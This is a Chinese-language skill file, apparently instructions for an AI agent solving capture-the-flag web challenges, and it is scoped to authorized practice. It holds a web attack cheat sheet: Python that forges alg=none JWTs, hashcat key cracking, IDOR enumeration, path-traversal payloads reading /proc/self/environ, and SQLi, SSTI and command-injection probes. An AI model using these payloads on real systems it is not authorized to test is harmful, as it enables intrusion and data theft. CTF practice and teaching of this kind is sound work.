---
name: web
description: WEB 打法 —— JWT（alg=none/弱密钥/kid）、BOLA/IDOR、文件读取与路径穿越、注入、容器靶机定位。
license: 仅限授权练习
metadata:
  author: cf-orchestrator
  version: "1.0"
---

# WEB 打法

## 一、入口侦察

- 首页/登录页/注释/`robots.txt`/`/static/js/*`。
- 找演示账号（页面提示、README、题面）。
- 记录登录后的 Cookie / Authorization / 角色字段。

## 二、JWT

解码：`base64url(header).base64url(payload).sig`（去掉 `=`）。

### alg=none（实测可用）

```python
import base64, json
b64 = lambda o: base64.urlsafe_b64encode(json.dumps(o, separators=(",",":")).encode()).rstrip(b"=").decode()
tok = b64({"alg":"none","typ":"JWT"}) + "." + b64({"user":"admin","role":"admin","iat":1770000000}) + "."
# GET /admin  Authorization: Bearer <tok>
```

### 弱密钥 HS256

```bash
hashcat -m 16500 jwt.txt rockyou.txt
# 或用字典自己 HMAC
```

### 其他

- `kid` 路径穿越/注入（`../../dev/null`、SQLi）。
- 角色字段：`role`、`isAdmin`、`userType`、`scope`。
- 未校验签名：改 payload 直接放行。

## 三、BOLA / IDOR

- 登录后抓 `/api/user/<id>`、`/api/ticket/<id>`、`/api/file?id=`。
- 顺序遍历 / 换管理员 id，看是否返回他人数据。
- 注意 403 与 404 的区别，判断对象是否存在。

## 四、文件读取

- 参数名：`file`、`path`、`filename`、`name`、`url`、`download`、`template`、`attachment`。
- 目标：`/flag.txt`、`/home/ctf/flag`、`/app/flag`、`/proc/self/environ`。
- 绕过：`../../`、`....//`、URL 编码、绝对路径、`file://`。

## 五、注入

- SQLi：`' or 1=1--`、报错/时间盲注。
- SSTI：`{{7*7}}`、`${7*7}`、`<%= 7*7 %>`。
- 命令注入：`;id`、`|id`、`$(id)`。

## 六、容器题

- 靶机地址用 `python tools/cf.py pods --name "<题目名>"` 获取（`destPort`）。
- 平台校验的是**本用户容器里的真实 flag**。页面展示的 flag 可能是镜像写死的展示值；若平台返回 `data:false`，继续找 `/flag.txt`、`/home/ctf/flag` 等真实文件（常见于下载/预览接口）。

## 纪律

- 只打题目靶机，不碰平台其他端口。
- 不用平台自身漏洞（actuator/越权管理接口/日志）取巧。

## 输出

`FLAG: flag{...}` + 账号 + 漏洞点 + 关键请求/响应 + flag 来源。
